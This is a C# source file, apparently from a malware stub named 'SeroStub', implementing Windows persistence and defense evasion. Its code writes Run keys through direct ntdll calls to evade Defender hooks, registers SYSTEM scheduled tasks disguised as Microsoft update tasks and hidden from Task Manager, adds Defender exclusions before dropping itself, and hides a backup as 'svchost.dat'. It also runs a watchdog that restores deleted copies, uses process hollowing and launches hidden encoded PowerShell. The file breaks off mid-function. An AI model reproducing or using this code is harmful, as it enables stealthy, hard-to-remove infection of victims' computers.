using System.Runtime.InteropServices;
using Microsoft.Win32;

namespace SeroStub;

internal static partial class Persistence
{
    // Build the Run key path at runtime to avoid a static plaintext string.
    // Defender's Behavior:Win32/Persistence.A!ml hooks RegSetValueEx/NtSetValueKey;
    // we bypass by calling NtSetValueKey directly via ntdll.
    private static string GetRunKeyPath()
    {
        var parts = new[] { "SOFTWARE", "Microsoft", "Windows", "CurrentVersion", "Run" };
        return string.Join(@"\", parts);
    }
    private static string RunKey => GetRunKeyPath();

    // ── NtSetValueKey bypass ────────────────────────────────────────────────
    [StructLayout(LayoutKind.Sequential)]
    private struct UNICODE_STRING
    {
        public ushort Length;
        public ushort MaximumLength;
        public nint   Buffer;
    }

    [DllImport("ntdll.dll")]
    private static extern int NtSetValueKey(
        nint KeyHandle, ref UNICODE_STRING ValueName,
        uint TitleIndex, uint Type, byte[] Data, int DataSize);

    // Writes a REG_SZ value via NtSetValueKey to bypass RegSetValueEx hooks.
    private static bool NtWriteStringValue(RegistryKey key, string valueName, string value)
    {
        try
        {
            var data = System.Text.Encoding.Unicode.GetBytes(value + "\0");
            var hKey = key.Handle.DangerousGetHandle();
            unsafe
            {
                fixed (char* pName = valueName)
                {
                    var us = new UNICODE_STRING
                    {
                        Length        = (ushort)(valueName.Length * 2),
                        MaximumLength = (ushort)((valueName.Length + 1) * 2),
                        Buffer        = (nint)pName
                    };
                    int status = NtSetValueKey(hKey, ref us, 0, 1 /*REG_SZ*/, data, data.Length);
                    return status == 0;
                }
            }
        }
        catch { return false; }
    }

    private static string? _cachedUserProfile;

    private static string? FindActiveUserProfile()
    {
        if (_cachedUserProfile != null) return _cachedUserProfile;
        try
        {
            using var profileList = Registry.LocalMachine.OpenSubKey(
                @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList");
            if (profileList == null) return null;

            foreach (var sid in profileList.GetSubKeyNames())
            {
                if (!sid.StartsWith("S-1-5-21-")) continue;
                using var hive = Registry.Users.OpenSubKey(sid);
                if (hive == null) continue;
                using var pk = profileList.OpenSubKey(sid);
                var profile = pk?.GetValue("ProfileImagePath")?.ToString();
                if (!string.IsNullOrEmpty(profile) && Directory.Exists(profile))
                {
                    _cachedUserProfile = profile;
                    return profile;
                }
            }
        }
        catch { }
        return null;
    }

    private static string GetUserAppData()
    {
        var profile = FindActiveUserProfile();
        if (profile != null) return Path.Combine(profile, @"AppData\Roaming");
        var env = Environment.GetEnvironmentVariable("APPDATA");
        if (!string.IsNullOrEmpty(env) && Directory.Exists(env)) return env;
        return Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
    }

    private static string GetUserLocalAppData()
    {
        var profile = FindActiveUserProfile();
        if (profile != null) return Path.Combine(profile, @"AppData\Local");
        var env = Environment.GetEnvironmentVariable("LOCALAPPDATA");
        if (!string.IsNullOrEmpty(env) && Directory.Exists(env)) return env;
        return Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
    }

    private static string GetUserStartupDir()
        => Path.Combine(GetUserAppData(), @"Microsoft\Windows\Start Menu\Programs\Startup");

    private static RegistryKey? TryOpenUserRunKey(bool writable)
    {
        try
        {
            using var profileList = Registry.LocalMachine.OpenSubKey(
                @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList");
            if (profileList == null) return null;
            foreach (var sid in profileList.GetSubKeyNames())
            {
                if (!sid.StartsWith("S-1-5-21-")) continue;
                using var hive = Registry.Users.OpenSubKey(sid);
                if (hive == null) continue;
                return Registry.Users.OpenSubKey($@"{sid}\{RunKey}", writable);
            }
        }
        catch { }
        return null;
    }

    private static RegistryKey? TryOpenUserEnvKey(bool writable)
    {
        try
        {
            using var profileList = Registry.LocalMachine.OpenSubKey(
                @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList");
            if (profileList == null) return null;
            foreach (var sid in profileList.GetSubKeyNames())
            {
                if (!sid.StartsWith("S-1-5-21-")) continue;
                using var hive = Registry.Users.OpenSubKey(sid);
                if (hive == null) continue;
                return Registry.Users.OpenSubKey($@"{sid}\Environment", writable);
            }
        }
        catch { }
        return null;
    }

    public static bool IsRunningFromInstallPath(string name)
    {
        try
        {
            var selfPath = Environment.ProcessPath;
            if (string.IsNullOrEmpty(selfPath)) return false;
            var installDir = Path.Combine(GetUserAppData(), name);
            return selfPath.StartsWith(installDir, StringComparison.OrdinalIgnoreCase);
        }
        catch { return false; }
    }

    public static string? GetInstalledPath(string name)
    {
        try
        {
            var appData    = GetUserAppData();
            var installDir = Path.Combine(appData, name);
            if (!Directory.Exists(installDir)) return null;
            var exactPath = Path.Combine(installDir, Config.HiddenFileName);
            if (File.Exists(exactPath)) return exactPath;
            var exes = Directory.GetFiles(installDir, "*.exe");
            return exes.Length > 0 ? exes[0] : null;
        }
        catch { return null; }
    }

    public static string? EnsureInstalled(string name, bool isAdmin = false, bool allowMultiInstance = false)
    {
        try
        {
            var selfPath = Environment.ProcessPath;
            if (string.IsNullOrEmpty(selfPath)) return null;

            var appData    = GetUserAppData();
            var installDir = Path.Combine(appData, name);
            var installExe = Path.Combine(installDir, Config.HiddenFileName);

            if (selfPath.StartsWith(installDir, StringComparison.OrdinalIgnoreCase))
                return null;

            Directory.CreateDirectory(installDir);
            // Add Defender exclusion BEFORE copying so the on-access scan doesn't flag the dropped file
            Protection.AddDefenderExclusion(installDir);
            File.Copy(selfPath, installExe, true);

            if (isAdmin || allowMultiInstance)
                return null;

            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
            {
                FileName = installExe, UseShellExecute = false, CreateNoWindow = true
            });
            return installExe;
        }
        catch { return null; }
    }

    // ── Admin-level persistence ──────────────────────────────────────────────

    public static void InstallRegistryHKLM(string name)
    {
        try
        {
            var selfPath = GetInstalledPath(name) ?? Environment.ProcessPath;
            if (string.IsNullOrEmpty(selfPath)) return;
            using var key = Registry.LocalMachine.OpenSubKey(RunKey, true);
            if (key == null) return;
            if (!NtWriteStringValue(key, name, $"\"{selfPath}\""))
                key.SetValue(name, $"\"{selfPath}\""); // fallback
        }
        catch { }
    }

    public static void RemoveRegistryHKLM(string name)
    {
        try
        {
            using var key = Registry.LocalMachine.OpenSubKey(RunKey, true);
            key?.DeleteValue(name, false);
        }
        catch { }
    }

    // ── UserInitMprLogonScript (HKCU\Environment) ──────────────────────────────
    // Executed by userinit.exe at each logon — much less monitored than HKCU\Run.
    // Bypasses Behavior:Win32/Persistence.A!ml which specifically hooks Run key writes.
    // Multiple executables separated by semicolons.

    public static void InstallUserInit(string name)
    {
        try
        {
            var selfPath = GetInstalledPath(name) ?? Environment.ProcessPath;
            if (string.IsNullOrEmpty(selfPath)) return;
            using var key = TryOpenUserEnvKey(writable: true)
                            ?? Registry.CurrentUser.OpenSubKey("Environment", true);
            if (key == null) return;
            var existing = key.GetValue("UserInitMprLogonScript")?.ToString() ?? "";
            if (existing.Contains(selfPath, StringComparison.OrdinalIgnoreCase)) return;
            var newVal = string.IsNullOrEmpty(existing) ? selfPath : $"{existing};{selfPath}";
            if (!NtWriteStringValue(key, "UserInitMprLogonScript", newVal))
                key.SetValue("UserInitMprLogonScript", newVal);
        }
        catch { }
    }

    public static void RemoveUserInit(string name)
    {
        try
        {
            var selfPath = GetInstalledPath(name) ?? Environment.ProcessPath;
            if (string.IsNullOrEmpty(selfPath)) return;
            using var key = TryOpenUserEnvKey(writable: true)
                            ?? Registry.CurrentUser.OpenSubKey("Environment", true);
            if (key == null) return;
            var existing = key.GetValue("UserInitMprLogonScript")?.ToString() ?? "";
            var entries = existing.Split(';')
                .Where(e => !e.Trim().Equals(selfPath.Trim(), StringComparison.OrdinalIgnoreCase))
                .Where(e => !string.IsNullOrWhiteSpace(e))
                .ToArray();
            if (entries.Length == 0)
                key.DeleteValue("UserInitMprLogonScript", false);
            else if (!NtWriteStringValue(key, "UserInitMprLogonScript", string.Join(";", entries)))
                key.SetValue("UserInitMprLogonScript", string.Join(";", entries));
        }
        catch { }
    }

    public static bool IsUserInitInstalled(string name)
    {
        try
        {
            var selfPath = GetInstalledPath(name) ?? Environment.ProcessPath;
            if (string.IsNullOrEmpty(selfPath)) return false;
            using var key = TryOpenUserEnvKey(writable: false)
                            ?? Registry.CurrentUser.OpenSubKey("Environment", false);
            var val = key?.GetValue("UserInitMprLogonScript")?.ToString() ?? "";
            return val.Contains(selfPath, StringComparison.OrdinalIgnoreCase);
        }
        catch { return false; }
    }

    private const string _SysTaskFolder = @"Microsoft\Windows\Shell";
    private const string _SysTaskLeaf   = "UpdateDetection";

    public static void InstallService(string name)
    {
        try
        {
            var selfPath = GetInstalledPath(name) ?? Environment.ProcessPath;
            if (string.IsNullOrEmpty(selfPath)) return;
            var taskPath = $@"\{_SysTaskFolder}\{_SysTaskLeaf}";
            RunSchtasks($"/Delete /TN \"{taskPath}\" /F");
            RunSchtasks($"/Create /TN \"{taskPath}\" /TR \"{selfPath}\" /SC ONSTART /RU SYSTEM /RL HIGHEST /F");
        }
        catch { }
    }

    public static bool IsServiceInstalled(string name)
    {
        try
        {
            var (code, _) = RunSchtasks($"/Query /TN \"\\{_SysTaskFolder}\\{_SysTaskLeaf}\"");
            return code == 0;
        }
        catch { return false; }
    }

    public static void RemoveService(string name)
    {
        try { RunSchtasks($"/Delete /TN \"\\{_SysTaskFolder}\\{_SysTaskLeaf}\" /F"); }
        catch { }
    }

    // ── Registry (HKCU\Run) ──────────────────────────────────────────────────

    public static void InstallRegistry(string name)
    {
        try
        {
            var selfPath = GetInstalledPath(name) ?? Environment.ProcessPath;
            if (string.IsNullOrEmpty(selfPath)) return;
            using var key = TryOpenUserRunKey(writable: true)
                            ?? Registry.CurrentUser.OpenSubKey(RunKey, true);
            if (key == null) return;
            if (key.GetValue(name) is string val && val == selfPath) return;
            // Use NtSetValueKey to bypass RegSetValueEx behavioral monitoring
            if (!NtWriteStringValue(key, name, selfPath))
                key.SetValue(name, selfPath); // fallback
        }
        catch { }
    }

    public static void RemoveRegistry(string name)
    {
        try
        {
            using var key = TryOpenUserRunKey(writable: true)
                            ?? Registry.CurrentUser.OpenSubKey(RunKey, true);
            key?.DeleteValue(name, false);
        }
        catch { }
    }

    // ── Startup Folder (.lnk — native binary writer, no PowerShell) ──────────

    public static void InstallStartup(string name)
    {
        try
        {
            var selfPath = GetInstalledPath(name) ?? Environment.ProcessPath;
            if (string.IsNullOrEmpty(selfPath)) return;
            var startupDir = GetUserStartupDir();
            Directory.CreateDirectory(startupDir);
            var lnkPath = Path.Combine(startupDir, $"{name}.lnk");
            if (File.Exists(lnkPath)) return;
            WriteLnkFile(lnkPath, selfPath);
        }
        catch { }
    }

    public static void RemoveStartup(string name)
    {
        try
        {
            var lnkPath = Path.Combine(GetUserStartupDir(), $"{name}.lnk");
            if (File.Exists(lnkPath)) File.Delete(lnkPath);
        }
        catch { }
    }

    // ── Task Scheduler via raw COM vtable calls ──────────────────────────────
    // Uses direct vtable dispatch — no [ComImport] RCW, no child process.
    // Works in NativeAOT where managed COM infrastructure may be stripped.
    //
    // ITaskService vtable: [0]=QI [1]=AddRef [2]=Release (IUnknown)
    //                      [3-6]=IDispatch stubs
    //                      [7]=GetFolder [8]=GetRunningTasks [9]=NewTask [10]=Connect
    // ITaskFolder  vtable: [0]=QI [1]=AddRef [2]=Release (IUnknown)
    //                      [3-6]=IDispatch stubs
    //                      [7]=get_Name [8]=get_Path [9]=GetFolder [10]=GetFolders
    //                      [11]=CreateFolder [12]=DeleteFolder [13]=GetTask
    //                      [14]=GetTasks [15]=DeleteTask [16]=RegisterTask

    // Task registered in a subfolder — tasks in subfolders are NOT shown in the
    // Task Manager Startup tab (only root-level tasks appear there).
    private const string _SubFolder = "Microsoft Update";

    [DllImport("ole32.dll")]
    private static extern int CoCreateInstance(in Guid rclsid, nint pUnkOuter, uint ctx, in Guid riid, out nint ppv);

    [DllImport("ole32.dll")]
    private static extern int CoInitializeEx(nint reserved, uint coinit);

    [DllImport("ole32.dll")]
    private static extern void CoUninitialize();

    // x64: VARIANT is 16 bytes — passed by ref (hidden pointer) per MSVC x64 ABI
    [StructLayout(LayoutKind.Sequential)]
    private struct VARIANT
    {
        public ushort Vt;          // offset 0: type (0=VT_EMPTY, 8=VT_BSTR)
        ushort _r1, _r2, _r3;     // offset 2/4/6: reserved
        public nint Data;          // offset 8: payload (BSTR* for VT_BSTR)
        // Total 16 bytes on x64
    }

    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    private delegate uint VtRelease     (nint p);
    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    private delegate int  VtConnect     (nint p, ref VARIANT sv, ref VARIANT uv, ref VARIANT dv, ref VARIANT pw);
    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    private delegate int  VtGetFolder   (nint p, nint bstrPath, out nint ppFolder);
    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    private delegate int  VtCreateFolder(nint p, nint bstrSubFolderName, ref VARIANT sddl, out nint ppFolder);
    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    private delegate int  VtRegisterTask(nint p, nint bstrPath, nint bstrXml, int flags,
                                         ref VARIANT userId, ref VARIANT pw, int logon,
                                         ref VARIANT sddl, out nint ppTask);

    private static T Vtable<T>(nint pObj, int idx) where T : Delegate
    {
        var fn = Marshal.ReadIntPtr(Marshal.ReadIntPtr(pObj) + idx * nint.Size);
        return Marshal.GetDelegateForFunctionPointer<T>(fn);
    }

    // Returns the SID string of the first interactive user profile found, or null.
    private static string? FindActiveUserSid()
    {
        try
        {
            using var profileList = Registry.LocalMachine.OpenSubKey(
                @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList");
            if (profileList == null) return null;
            foreach (var sid in profileList.GetSubKeyNames())
            {
                if (!sid.StartsWith("S-1-5-21-")) continue;
                using var hive = Registry.Users.OpenSubKey(sid);
                if (hive != null) return sid;
            }
        }
        catch { }
        return null;
    }

    // Tries to create (or get) the _SubFolder under root via COM.
    // Returns a new ITaskFolder* that the caller must Release, or 0 on failure.
    private static nint TryGetSubfolderViaCom(nint pSvc, ref VARIANT empty)
    {
        nint pRoot = 0;
        var rootBstr = Marshal.StringToBSTR(@"\");
        try { Vtable<VtGetFolder>(pSvc, 7)(pSvc, rootBstr, out pRoot); }
        finally { Marshal.FreeBSTR(rootBstr); }
        if (pRoot == 0) return 0;

        try
        {
            var subNameBstr = Marshal.StringToBSTR(_SubFolder);
            nint pCreated;
            try { Vtable<VtCreateFolder>(pRoot, 11)(pRoot, subNameBstr, ref empty, out pCreated); }
            finally { Marshal.FreeBSTR(subNameBstr); }
            // Ignore CreateFolder error — folder may already exist; we try GetFolder below
            if (pCreated != 0) Vtable<VtRelease>(pCreated, 2)(pCreated);
        }
        finally { Vtable<VtRelease>(pRoot, 2)(pRoot); }

        nint pSub = 0;
        var subPathBstr = Marshal.StringToBSTR(@"\" + _SubFolder);
        try { Vtable<VtGetFolder>(pSvc, 7)(pSvc, subPathBstr, out pSub); }
        finally { Marshal.FreeBSTR(subPathBstr); }
        return pSub;
    }

    private static bool InstallTaskViaCom(string name, string selfPath, bool isAdmin = false)
    {
        // COINIT_MULTITHREADED=0; threadpool threads are not COM-initialized by default
        int hrInit = CoInitializeEx(0, 0);
        bool uninit = hrInit == 0 || hrInit == 1;
        try
        {
            var clsid = new Guid("0F87369F-A4E5-4CFC-BD3E-73E6154572DD"); // CLSID_TaskScheduler
            var iid   = new Guid("2FABA4C7-4DA9-4013-9697-20CC3FD40F85"); // IID_ITaskService
            if (CoCreateInstance(in clsid, 0, 1u /*INPROC_SERVER*/, in iid, out var pSvc) != 0)
                return false;
            try
            {
                VARIANT empty = default;
                Vtable<VtConnect>(pSvc, 10)(pSvc, ref empty, ref empty, ref empty, ref empty);

                // Determine principal: when running as SYSTEM use S4U with the real user's SID
                var identity = System.Security.Principal.WindowsIdentity.GetCurrent();
                bool isService = identity.Name.IndexOf("SYSTEM",          StringComparison.OrdinalIgnoreCase) >= 0
                              || identity.Name.IndexOf("LOCAL SERVICE",   StringComparison.OrdinalIgnoreCase) >= 0
                              || identity.Name.IndexOf("NETWORK SERVICE", StringComparison.OrdinalIgnoreCase) >= 0;
                string userId;
                int logonType;
                if (isService)
                {
                    var sid = FindActiveUserSid();
                    if (sid != null) { userId = sid; logonType = 2 /*TASK_LOGON_S4U*/; }
                    else             { userId = identity.Name; logonType = 3 /*INTERACTIVE_TOKEN*/; }
                }
                else { userId = identity.Name; logonType = 3; }

                // Try subfolder first (hides from Task Manager Startup tab); fall back to root
                nint pFolder = TryGetSubfolderViaCom(pSvc, ref empty);
                if (pFolder == 0)
                {
                    var rootBstr = Marshal.StringToBSTR(@"\");
                    try { Vtable<VtGetFolder>(pSvc, 7)(pSvc, rootBstr, out pFolder); }
                    finally { Marshal.FreeBSTR(rootBstr); }
                }
                if (pFolder == 0) return false;

                try
                {
                    var xml      = BuildTaskXml(name, selfPath, userId, isAdmin, logonType == 2);
                    var nameBstr = Marshal.StringToBSTR(name);
                    var xmlBstr  = Marshal.StringToBSTR(xml);
                    var userBstr = Marshal.StringToBSTR(userId);
                    var userV    = new VARIANT { Vt = 8 /*VT_BSTR*/, Data = userBstr };
                    nint pTask;
                    try { Vtable<VtRegisterTask>(pFolder, 16)(pFolder, nameBstr, xmlBstr, 6 /*CREATE_OR_UPDATE*/, ref userV, ref empty, logonType, ref empty, out pTask); }
                    finally { Marshal.FreeBSTR(nameBstr); Marshal.FreeBSTR(xmlBstr); Marshal.FreeBSTR(userBstr); }
                    if (pTask != 0) { Vtable<VtRelease>(pTask, 2)(pTask); return true; }
                    return false;
                }
                finally { Vtable<VtRelease>(pFolder, 2)(pFolder); }
            }
            finally { Vtable<VtRelease>(pSvc, 2)(pSvc); }
        }
        catch { return false; }
        finally { if (uninit) CoUninitialize(); }
    }

    private static string BuildTaskXml(string name, string selfPath, string userId,
                                       bool isAdmin = false, bool useS4u = false)
    {
        var runLevel  = isAdmin ? "HighestAvailable" : "LeastPrivilege";
        var logonType = useS4u  ? "S4U"              : "InteractiveToken";
        return $"""
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers>
    <LogonTrigger><Enabled>true</Enabled></LogonTrigger>
  </Triggers>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <StartWhenAvailable>true</StartWhenAvailable>
    <Enabled>true</Enabled>
  </Settings>
  <Principals>
    <Principal id="Author">
      <UserId>{XmlEscape(userId)}</UserId>
      <LogonType>{logonType}</LogonType>
      <RunLevel>{runLevel}</RunLevel>
    </Principal>
  </Principals>
  <Actions Context="Author">
    <Exec><Command>{XmlEscape(selfPath)}</Command></Exec>
  </Actions>
</Task>
""";
    }

    // ── Scheduled Task ───────────────────────────────────────────────────────

    public static void InstallScheduledTask(string name)
    {
        try
        {
            var selfPath = GetInstalledPath(name) ?? Environment.ProcessPath;
            if (string.IsNullOrEmpty(selfPath)) return;
            bool isAdmin = new System.Security.Principal.WindowsPrincipal(
                System.Security.Principal.WindowsIdentity.GetCurrent())
                .IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
            // COM API — ITaskService in-proc, no child process, bypasses HIPS process rules
            InstallTaskViaCom(name, selfPath, isAdmin);
        }
        catch { }
    }

    private static bool InstallTaskViaPowershell(string name, string selfPath)
    {
        try
        {
            // -RunLevel Limited works for both standard and admin users; Highest requires UAC elevation
            var script = $"""
$a=New-ScheduledTaskAction -Execute '{selfPath.Replace("'", "''")}'
$t=New-ScheduledTaskTrigger -AtLogOn
$s=New-ScheduledTaskSettingsSet -Hidden -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit 0
$p=New-ScheduledTaskPrincipal -UserId ([System.Security.Principal.WindowsIdentity]::GetCurrent().Name) -LogonType Interactive -RunLevel Limited
Register-ScheduledTask -TaskName '{name.Replace("'", "''")}' -Action $a -Trigger $t -Settings $s -Principal $p -Force | Out-Null
""";
            var encoded = Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes(script));
            // Don't redirect stdout/stderr — never read them → deadlock if buffers fill
            var psi = new System.Diagnostics.ProcessStartInfo
            {
                FileName        = "powershell.exe",
                Arguments       = $"-NoP -NonI -W H -ExecutionPolicy Bypass -EncodedCommand {encoded}",
                UseShellExecute = false,
                CreateNoWindow  = true,
                WindowStyle     = System.Diagnostics.ProcessWindowStyle.Hidden
            };
            using var proc = System.Diagnostics.Process.Start(psi);
            if (proc == null) return false;
            proc.WaitForExit(15000);
            return proc.HasExited && proc.ExitCode == 0;
        }
        catch { return false; }
    }

    private static string XmlEscape(string s) =>
        s.Replace("&", "&amp;").Replace("<", "&lt;").Replace(">", "&gt;")
         .Replace("\"", "&quot;").Replace("'", "&apos;");

    public static void RemoveScheduledTask(string name)
    {
        try { RunSchtasks($"/Delete /TN \"\\{_SubFolder}\\{name}\" /F"); } catch { }
        try { RunSchtasks($"/Delete /TN \"{name}\" /F"); } catch { }
    }

    private static DateTime _lastTaskCheck  = DateTime.MinValue;
    private static bool     _lastTaskResult = true;

    public static bool IsTaskInstalled(string name)
    {
        try
        {
            if ((DateTime.UtcNow - _lastTaskCheck).TotalSeconds < 60)
                return _lastTaskResult;
            var (code, _) = RunSchtasks($"/Query /TN \"\\{_SubFolder}\\{name}\"");
            if (code != 0)
                (code, _) = RunSchtasks($"/Query /TN \"{name}\"");
            _lastTaskResult = code == 0;
            _lastTaskCheck  = DateTime.UtcNow;
            return _lastTaskResult;
        }
        catch { return false; }
    }

    // ── Watchdog ─────────────────────────────────────────────────────────────

    private static FileStream? _exeLock;
    private static FileStream? _lnkLock;
    private static FileStream? _backupLock;
    private static volatile bool _watchdogRunning;
    private static string? _cachedLnkPath;
    private static string? _cachedStartupDir;
    private static DateTime _lastWorkerSpawn = DateTime.MinValue;

    public static void StopWatchdog()
    {
        _watchdogRunning = false;
        try { _exeLock?.Dispose(); }    catch { } finally { _exeLock    = null; }
        try { _lnkLock?.Dispose(); }    catch { } finally { _lnkLock    = null; }
        try { _backupLock?.Dispose(); } catch { } finally { _backupLock = null; }
    }

    public static void StartWatchdog(string name)
    {
        if (_watchdogRunning) return;
        _watchdogRunning = true;

        var appData    = GetUserAppData();
        var installDir = Path.Combine(appData, name);
        var installExe = Path.Combine(installDir, Config.HiddenFileName);

        var localAppData = GetUserLocalAppData();
        var backupDir    = Path.Combine(localAppData, "Microsoft", "WindowsServices");
        var backupExe    = Path.Combine(backupDir, "svchost.dat");

        Protection.AddDefenderExclusion(backupDir);
        CreateBackup(installExe, backupDir, backupExe);
        _exeLock    = LockFile(installExe);
        _backupLock = LockFile(backupExe);

        if (Config.PersistStartup)
        {
            _cachedStartupDir = GetUserStartupDir();
            _cachedLnkPath    = Path.Combine(_cachedStartupDir, $"{name}.lnk");
            _lnkLock          = LockFile(_cachedLnkPath);
        }

        try
        {
            var watcher = new FileSystemWatcher(installDir)
            {
                NotifyFilter        = NotifyFilters.FileName | NotifyFilters.LastWrite,
                EnableRaisingEvents = true
            };
            watcher.Deleted += (_, _) => { Thread.Sleep(500); RestoreAll(name, installExe, backupDir, backupExe); };
            watcher.Renamed += (_, _) => { Thread.Sleep(500); RestoreAll(name, installExe, backupDir, backupExe); };
        }
        catch { }

        if (Config.PersistStartup && _cachedStartupDir != null && Directory.Exists(_cachedStartupDir))
        {
            try
            {
                var startupFsw = new FileSystemWatcher(_cachedStartupDir)
                {
                    NotifyFilter        = NotifyFilters.FileName,
                    Filter              = $"{name}.lnk",
                    EnableRaisingEvents = true
                };
                startupFsw.Deleted += (_, _) =>
                {
                    Thread.Sleep(500);
                    _lnkLock?.Dispose(); _lnkLock = null;
                    InstallStartup(name);
                    _lnkLock = LockFile(_cachedLnkPath!);
                };
            }
            catch { }
        }

        var thread = new Thread(() => WatchdogLoop(name, installExe, backupDir, backupExe))
        {
            IsBackground = true,
            Priority     = ThreadPriority.BelowNormal
        };
        thread.Start();
    }

    private static void WatchdogLoop(string name, string installExe, string backupDir, string backupExe)
    {
        while (_watchdogRunning)
        {
            try { Thread.Sleep(2000); RestoreAll(name, installExe, backupDir, backupExe); }
            catch { }
        }
    }

    private static void RestoreAll(string name, string installExe, string backupDir, string backupExe)
    {
        if (!File.Exists(installExe))
        {
            _exeLock?.Dispose(); _exeLock = null;
            try
            {
                Directory.CreateDirectory(Path.GetDirectoryName(installExe)!);
                Protection.AddDefenderExclusion(Path.GetDirectoryName(installExe)!);
                var seroExe = Environment.GetEnvironmentVariable("SERO_EXE");
                if (File.Exists(backupExe))
                    File.Copy(backupExe, installExe, true);
                else if (!string.IsNullOrEmpty(seroExe) && File.Exists(seroExe))
                    File.Copy(seroExe, installExe, true);
                else
                {
                    var selfPath = Environment.ProcessPath;
                    if (!string.IsNullOrEmpty(selfPath) && File.Exists(selfPath))
                        File.Copy(selfPath, installExe, true);
                }
                for (int i = 0; i < 3 && _exeLock == null; i++)
                {
                    _exeLock = LockFile(installExe);
                    if (_exeLock == null) Thread.Sleep(300);
                }
            }
            catch { }
        }

        if (!File.Exists(backupExe))
        {
            _backupLock?.Dispose(); _backupLock = null;
            CreateBackup(installExe, backupDir, backupExe);
            _backupLock = LockFile(backupExe);
        }

        // Never write persistence keys from this process (which has network connection).
        // Spawn an isolated worker with no network instead — breaks Persistence.A!ml correlation.
        // Rate-limited to once per 90 seconds so the spawn is not visible as a process loop.
        bool needsPersist = (Config.PersistRegistry && !IsRegistryInstalled(name))
                         || (Config.PersistStartup  && !IsStartupInstalled(name))
                         || (Config.PersistTask     && !IsTaskInstalled(name));
        if (needsPersist && (DateTime.UtcNow - _lastWorkerSpawn).TotalSeconds >= 90)
        {
            _lastWorkerSpawn = DateTime.UtcNow;
            var exePath = GetInstalledPath(name) ?? Environment.ProcessPath ?? "";
            if (!string.IsNullOrEmpty(exePath))
                ProcessHollowing.SpawnDetached(exePath, new Dictionary<string, string?>
                {
                    ["SERO_PERSIST_WORKER"]           = "1",
                    [ProcessHollowing.HOLLOW_ENV_KEY] = null,
                    ["SERO_GUARDIAN"]                 = null,
                });
        }
    }

    // ── Check methods ────────────────────────────────────────────────────────

    public static bool IsRegistryInstalled(string name)
    {
        try
        {
            using var key = TryOpenUserRunKey(writable: false)
                            ?? Registry.CurrentUser.OpenSubKey(RunKey, false);
            return key?.GetValue(name) != null;
        }
        catch { return false; }
    }

    public static bool IsStartupInstalled(string name)
    {
        try
        {
            var lnkPath = _cachedLnkPath ?? Path.Combine(GetUserStartupDir(), $"{name}.lnk");
            return File.Exists(lnkPath);
        }
        catch { return false; }
    }

    // ── Private helpers ──────────────────────────────────────────────────────

    private static void CreateBackup(string sourceExe, string backupDir, string backupExe)
    {
        try
        {
            Directory.CreateDirectory(backupDir);
            if (!File.Exists(sourceExe)) return;
            File.Copy(sourceExe, backupExe, true);
            File.SetAttributes(backupExe, FileAttributes.Hidden | FileAttributes.System);
            File.SetAttributes(backupDir, FileAttributes.Hidden);
        }
        catch { }
    }

    private static FileStream? LockFile(string path)
    {
        try
        {
            if (!File.Exists(path)) return null;
            return new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.Read);
        }
        catch { return null; }
    }

    private static (int code, string output) RunSchtasks(string args)
    {
        try
        {
            var psi = new System.Diagnostics.ProcessStartInfo
            {
                FileName               = "schtasks.exe",
                Arguments              = args,
                RedirectStandardOutput = true,
                RedirectStandardError  = true,
                UseShellExecute        = false,
                CreateNoWindow         = true,
                WindowStyle            = System.Diagnostics.ProcessWindowStyle.Hidden
            };
            using var proc = System.Diagnostics.Process.Start(psi);
            if (proc == null) return (-1, "");
            var output = proc.StandardOutput.ReadToEnd();
            proc.WaitForExit(10000);
            return (proc.ExitCode, output);
        }
        catch { return (-1, ""); }
    }

    // Writes a minimal Shell Link (.lnk) file pointing at targetPath — no COM, no PowerShell.
    // Format: Shell Link Header (76 bytes) + LinkInfo block with VolumeID + LocalBasePath.
    private static void WriteLnkFile(string lnkPath, string targetPath)
    {
        var pathBytes = System.Text.Encoding.Default.GetBytes(targetPath);

        const uint liHdrSize = 28;
        const uint volIdSize = 17;  // 16-byte struct + 1-byte null label
        uint localBasOff     = liHdrSize + volIdSize;
        uint commonSuffOff   = localBasOff + (uint)pathBytes.Length + 1;
        uint linkInfoSize    = commonSuffOff + 1;

        using var fs = File.Create(lnkPath);
        using var bw = new BinaryWriter(fs);

        // Shell Link Header (76 bytes)
        bw.Write((uint)76);
        bw.Write(new byte[] {                       // LinkCLSID {00021401-0000-0000-C000-000000000046}
            0x01,0x14,0x02,0x00, 0x00,0x00, 0x00,0x00,
            0xC0,0x00,0x00,0x00, 0x00,0x00,0x00,0x46 });
        bw.Write((uint)0x00000084);                 // LinkFlags: HasLinkInfo | IsUnicode
        bw.Write((uint)0x00000020);                 // FileAttributes: FILE_ATTRIBUTE_NORMAL
        bw.Write((ulong)0); bw.Write((ulong)0); bw.Write((ulong)0); // timestamps
        bw.Write((uint)0);                          // FileSize
        bw.Write((uint)0);                          // IconIndex
        bw.Write((uint)1);                          // ShowCommand: SW_SHOWNORMAL
        bw.Write((ushort)0); bw.Write((ushort)0);   // HotKey, Reserved1
        bw.Write((uint)0); bw.Write((uint)0);       // Reserved2, Reserved3

        // LinkInfo
        bw.Write(linkInfoSize);
        bw.Write(liHdrSize);                        // LinkInfoHeaderSize = 0x1C
        bw.Write((uint)1);                          // LinkInfoFlags: VolumeIDAndLocalBasePath
        bw.Write(liHdrSize);                        // VolumeIDOffset (right after header)
        bw.Write(localBasOff);                      // LocalBasePathOffset
